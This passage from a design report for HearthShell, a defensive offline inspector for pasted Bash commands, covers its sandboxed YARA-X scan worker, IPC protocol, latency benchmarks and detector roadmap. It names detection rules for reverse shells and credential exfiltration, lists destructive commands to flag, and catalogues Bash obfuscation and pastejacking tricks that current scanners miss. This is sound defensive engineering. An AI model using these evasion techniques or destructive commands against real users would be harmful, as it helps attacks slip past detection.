- **Recommended Environment:** `env={"RAYON_NUM_THREADS": "1"}` (matches `monitor.py:235` and `core/tests/release.py:54`; keeps worker single-threaded and RSS at `~25.9 MiB`).
- **Pre-Confinement Warmup (`main.rs:351-356`):**
  1. Compiles all 17 embedded YARA-X rules (`RULES`, `main.rs:14-311`: EICAR, 8 ELF rules, 8 script rules including `script_staged_download_exec`, `script_reverse_shell`, `script_credential_exfil`, `script_linux_persistence_dropper`, `script_ai_agent_mcp_hijack`, etc.).
  2. Instantiates `yara_x::Scanner` and runs `scanner.scan(b"")` to warm the YARA-X WASM runtime **before** W^X `PROT_EXEC` lockdown.
  3. Calls `hearth_probe::ProbeEngine::new()` to pre-compile all Stage 0–3 Aho-Corasick DFAs and regex automata.
  4. Calls `hearth_ipc::confine(false)` to permanently lock down the process before reading any untrusted IPC message.

### 3.2 Landlock + Seccomp-BPF Confinement Guarantees (`hearth-ipc/src/lib.rs:236-380`)

When `hearth_ipc::confine(false)` executes (x86-64 only; fails closed on non-x86_64):
1. **Unprivileged & Zero-Capability Precondition:** Reads `/proc/self/status`; aborts if `geteuid() == 0` or any of `CapPrm`, `CapEff`, `CapAmb` is non-zero (`0000000000000000`).
2. **`PR_SET_NO_NEW_PRIVS`:** Set to `1` irreversibly.
3. **Landlock (`fetch = false`):**
   - Queries kernel Landlock ABI via `SYS_landlock_create_ruleset(0, 0, LANDLOCK_CREATE_RULESET_VERSION)`.
   - Handles all filesystem access bits for ABI 1–5 (`13..16` bits) and adds **zero path rules** (default-deny all filesystem opens/writes/execs).
   - On Landlock ABI `>= 4`, also handles `LANDLOCK_ACCESS_NET_BIND_TCP | LANDLOCK_ACCESS_NET_CONNECT_TCP` with **zero rules** (default-deny all TCP bind/connect).
   - Enforces via `SYS_landlock_restrict_self`.
4. **Seccomp-BPF (`SYS_seccomp(SECCOMP_SET_MODE_FILTER, SECCOMP_FILTER_FLAG_TSYNC, &program)`):**
   - Verifies `AUDIT_ARCH_X86_64` (`0xc000003e`); kills process on architecture mismatch (`SECCOMP_RET_KILL_PROCESS`).
   - Strict allowlist of **35 syscalls**: `read`, `write`, `pread64`, `close`, `fstat`, `newfstatat`, `statx`, `fcntl`, `munmap`, `brk`, `madvise`, `mremap`, `sigaltstack`, `rt_sigreturn`, `rt_sigaction`, `rt_sigprocmask`, `sched_yield`, `futex`, `clock_gettime`, `clock_nanosleep`, `getrandom`, `getpid`, `gettid`, `recvmsg`, `sendmsg`, `exit`, `exit_group`, `lseek`, `readv`, `writev`, `sched_getaffinity`, `poll`, `ppoll`, `getuid`, `geteuid`.
   - **W^X Enforcement on `mmap` & `mprotect`:** Inspects `prot` argument (offset `32` in `seccomp_data`); if `prot & PROT_EXEC != 0`, rejects with `SECCOMP_RET_ERRNO | EPERM`; otherwise allows.
   - **Default Action:** `SECCOMP_RET_ERRNO | EPERM` for all other syscalls (`openat`, `socket`, `connect`, `execve`, `fork`, `clone`, `memfd_create`, `ptrace`, `ioctl`, etc. are all blocked).

### 3.3 Exact Wire Protocol & FD Validation Contract

| Property | Exact Specification (Verified in Code & Live Test) |
| :--- | :--- |
| **Socket Type** | `socket.socketpair(socket.AF_UNIX, socket.SOCK_SEQPACKET)` |
| **Channel Plumbing** | Child socket passed as `stdin` (FD `0`); parent closes child end immediately after `Popen` |
| **Request Framing** | Single `sendmsg`: payload MUST be exact 4 bytes `b"scan"` (`LIMIT = 65536`); ancillary control message `[(SOL_SOCKET, SCM_RIGHTS, struct.pack("i", fd))]` with **exactly 1 FD** |
| **Invalid Request Behavior** | Payload `!= b"scan"` or FD count `!= 1` or `MSG_TRUNC`/`MSG_CTRUNC` -> worker returns error and exits loop |
| **In-Worker FD Validation** (`main.rs:312-349`) | 1. `metadata().is_file()` must be `true`<br>2. `metadata().len() <= 16 * 1024 * 1024` (16 MiB)<br>3. `fcntl(fd, F_GETFL) & O_ACCMODE == O_RDONLY` (**writable FDs return `b"incomplete"`!**)<br>4. Reads entire file via `read_exact_at(&mut buf, 0)`<br>5. Runs YARA-X `scanner.scan(&buf)`; if no YARA hit, runs `probe.scan_bytes("", &buf).detected` (content-only, empty filename hint)<br>6. Rechecks `(is_file, len, ctime, ctime_nsec)` post-scan; any change returns `b"incomplete"` |
| **Response Framing** | Single `recv(64)` datagram, **no FD attached**, **no JSON**, **no trailing newline**, **no request ID**. Exact ASCII token:<br>• `b"no-match"` — clean across YARA-X and `hearth-probe`<br>• `b"review"` — matched YARA-X or `hearth-probe` (`detected == true`)<br>• `b"incomplete"` — FD rejected (writable, non-regular, `> 16 MiB`, OOM, or TOCTOU metadata change) |
| **Protocol Contrast vs `scanner.py` (`Engine`)** | `scanner.py`'s `Engine` talks to the C ClamAV worker `hearth-engine` using 1-byte `b"S"` + `SCM_RIGHTS` -> `OK` / `HIT <sig>` / `REVIEW <sig>` / `ERR <msg>` / `LAYER ...`. **Do not confuse the two protocols:** `hearth-scan-worker` requires `b"scan"` and replies `b"review"` / `b"no-match"` / `b"incomplete"`. |
| **Error Recovery Rule** | Because replies carry no request ID, on any timeout or unexpected packet the parent **must close the socket and kill/respawn the worker** (`monitor.py:240-243`). |

### 3.4 Live Empirical Verification & Latency Measurements

Executed read-only from Python against `HearthAV/core/target/release/hearth-scan-worker` (`2026-12-19`):

- **Confined Worker `/proc/<pid>/status` Verification:**
  - `Uid: 1000 1000 1000 1000`, `Gid: 1000 1000 1000 1000`
  - `NoNewPrivs: 1`, `Seccomp: 2` (`Seccomp_filters: 3`)
  - `CapPrm: 0000000000000000`, `CapEff: 0000000000000000`, `CapAmb: 0000000000000000`
  - `VmRSS: 25868 kB` (~25.3 MiB), `Threads: 1`
- **Functional & Zero-Disk-Write `memfd` Checks:**
  - Regular `O_RDONLY` benign file (`b"echo hello world\n"`): `b"no-match"` (cold first scan `99.959 ms` send-to-recv; `101.528 ms` from `Popen`).
  - Writable `tempfile.TemporaryFile()` (`O_RDWR`): `b"incomplete"` (`0.039 ms`) — confirms `O_RDONLY` enforcement.
  - Raw `os.memfd_create(...)` FD (`O_RDWR`): `b"incomplete"` (`0.050 ms`) — **critical pitfall for in-memory callers!**
  - Same `memfd` reopened `O_RDONLY` via `os.open(f"/proc/self/fd/{mfd}", os.O_RDONLY | os.O_CLOEXEC)`: **`b"no-match"` (`0.079 ms`)** — **proves HearthShell can scan untrusted clipboard buffers and deobfuscated views in the Rust Landlock+seccomp worker with ZERO disk writes!** (Optional `F_ADD_SEALS(F_SEAL_WRITE | F_SEAL_SHRINK | F_SEAL_GROW | F_SEAL_SEAL)` further hardens against mutation.)
  - EICAR test string (`O_RDONLY`): **`b"review"` (`0.061 ms`)**.
- **Steady-State Latency Benchmarks (Warm Persistent Worker):**
  - Tiny benign buffer (`17 B`, `N = 50`): **min `0.022 ms`, median `0.023 ms`, p95 `0.027 ms`, max `0.047 ms`**.
  - Realistic script (`4 KiB`, `N = 20`): **min `0.107 ms`, median `0.108 ms`, p95 `0.177 ms`, max `0.177 ms`**.
- **Architectural Implication for HearthShell:** Because a single warm worker scan takes **`~0.02–0.18 ms`** (~100 microseconds) with only `25 MiB` RSS, HearthShell can cleanly fan out **every recovered deobfuscation view** (raw clipboard, visual-de-spoofed view, AST-canonicalized view, recursively decoded payload layers) through the Landlock+seccomp Rust worker in `< 2 ms` total—while using Python `hearthprobe.scan_bytes()` (or a future detailed JSON mode) to obtain structured signal codes and MITRE ATT&CK metadata for UI attribution.

---

## 4. Comparative Baseline Matrix

| Capability / Dimension | **ClamAV (`libclamav` / `hearth-engine`)** | **ShellCheck** | **explainshell** | **VirusTotal / Cloud Sandboxes** | **HearthAV 4.1 (`scanner.py` + `HearthProbe` + `hearth-scan-worker`)** | **Target HearthShell (Branch 4)** |
| :--- | :---: | :---: | :---: | :---: | :---: | :---: |
| **100% Offline / Zero-Cloud Privacy** | Yes (local DB) | Yes | Partial (web default; self-host heavy) | **No** (uploads secrets/tokens to 3rd party) | Yes (strictly local) | **Yes** (zero network, zero telemetry) |
| **Zero-Execution Guarantee** | Yes | Yes | Yes | **No** (dynamic detonation in remote VM) | Yes | **Yes** (static + bounded symbolic eval only) |
| **Full Bash Lexer & AST Parser** | None | **Strong** (Haskell POSIX/Bash parser) | Partial (bashlex subset) | None / dynamic | **None** (regex + bounded scalar vars) | **Yes** (C11/Python Bash lexer + AST) |
| **Adversarial Bash Deobfuscation** (`IFS`, `${x:1:4}`, namerefs, arrays, braces, globs, mid-word `\`, pipelines) | Minimal (static sigs) | **None** (lints syntax, does not symbolically unwind) | **None** | Dynamic only (misses env-gated / non-runnable snippets) | **Partial** (handles B64/Hex/XOR/scalar `$a$b`/`printf -v`; **misses 100% of Bash slicing/arrays/braces/globs/`\`/custom `IFS`**) | **Deep** (bounded abstract symbolic Bash evaluator + recursive codec unwrapper) |
| **Terminal Visual-Spoofing Forensics** (`\r`, ANSI CSI, OSC 52, bracketed paste, BiDi, Unicode Tags, off-screen padding) | None | None (may emit minor SC warning on raw `\r`) | None | None | **None** (strips ZW/BiDi silently; demotes `obf.zero_width_chars` to `0.25` T0 clean) | **Full** (virtual terminal renderer diff + CSI/OSC52/BiDi/Tag/pastejack detector) |
| **Destructive / Admin-Sabotage Shell Semantics** (`rm -rf`, `dd`, `mkfs`, `chmod 777`, fork bomb) | None | Minimal (a few lint warnings like SC2115) | Manpage flag lookup only (no risk judgment) | Low (not malware signatures) | **None** (0/4 detected in audit) | **Full** (command/flag risk ontology + blast-radius classification) |
| **APT / Multi-Stage Malware & Embedded Payload Detection** | Strong on known sigs; weak on novel scripts | None | None | Strong on known hashes/IOCs | **Strong** (YARA-X + 5-stage HearthProbe ACG/XOR/ELF/polyglot) | **Strong** (multi-view HearthProbe + Rust `hearth-scan-worker` bridge) |
| **Plain-English User Explanation** | None (cryptic sig names) | Linter warnings for developers | Flag-by-flag manpage excerpts (no intent/threat synthesis) | Analyst-oriented IOC dumps | Generic 1-line alerts (`Needs review`) / 1-bit `review` | **Deterministic offline NL translator** (intent, targets, network hosts, visual-trick warnings) |
| **Clipboard Isolation & Auto-Scrubbing** | None | None | None | None | **None** | **Atomic X11/Wayland clipboard ingest, auto-scrub & anti-accident-paste UX** |
| **Process Confinement of Parser/Inspector** | Landlock+seccomp in `hearth-engine` | Unconfined host binary | Unconfined web/Python | Remote VM | **Landlock + seccomp-BPF + W^X** in `hearth-scan-worker` (Python `HearthProbe` runs in-process) | **C11 Landlock+seccomp+namespace worker** + Rust `hearth-scan-worker` via `O_RDONLY` `memfd` |
| **Typical Single-Command Latency** | ~5–50 ms (after ~10s DB load) | ~20–80 ms (process spawn) | ~50–300 ms (HTTP/DB) | 10–120+ seconds | `~0.02–0.18 ms` (warm Rust worker); `~1–5 ms` (Py HearthProbe) | **Target `< 15 ms` end-to-end** (warm workers) |

---

## 5. Summary of Actionable Design Requirements for Cycle 2+

1. **Zero-Disk-Write Bridge to `hearth-scan-worker`:** Wrap `HearthAV/core/target/release/hearth-scan-worker` in a persistent IPC client using `os.memfd_create()` + `F_ADD_SEALS` + `os.open(f"/proc/self/fd/{mfd}", os.O_RDONLY | os.O_CLOEXEC)` over `AF_UNIX` `SOCK_SEQPACKET` (`b"scan"` + `SCM_RIGHTS`), feeding raw + de-spoofed + symbolically unfolded views in `< 1 ms` total.
2. **Close the 21/28 Empirical Bash Evasion Gaps First:** Build a dedicated zero-execution Bash lexer/AST and bounded symbolic evaluator covering unquoted mid-word `\`, unset/positional empty vars (`$@`, `$*`, `${unset}`), custom `IFS`, `${var:off:len}`, `${var/a/b}`, `${var,,}`, `${!ref}`, `declare -n`, indexed/associative arrays, brace expansion, command-path globs, process substitutions, and pipeline transforms (`tr`, `sed`, `rev`, `xxd`, `base64`), then feed the canonicalized output into **both** HearthProbe and the deterministic NL translator.
3. **Treat Terminal Visual Spoofing as a First-Class Primary Signal:** Unlike file-scanning HearthProbe (which suppresses lone `obf.zero_width_chars` to avoid benign i18n text FPs), a copy-pasted Bash command containing `\r` overwrites, ANSI CSI/OSC52, bracketed-paste breakouts (`\x1b[201~`), BiDi overrides (`U+202A..U+202E`, `U+2066..U+2069`), Unicode Tags (`U+E0000..U+E007F`), hidden newlines, or off-screen whitespace padding must always raise an explicit **Visual Deception / Pastejacking** warning and render a side-by-side *"What it looks like"* vs *"What Bash will actually run"* diff.
4. **Preserve Upstream HearthAV Invariants:** Keep `HearthAV/` untouched during research cycles; design the GTK3 Command Inspector widget and clipboard scrubber to slot directly into `desktop.py`'s `Window` class (`self.nav`, `self.stack`, `CSS`, `GLib.idle_add`, `scanner.safe()`, and `guard.SOURCES`) for clean upstream integration.
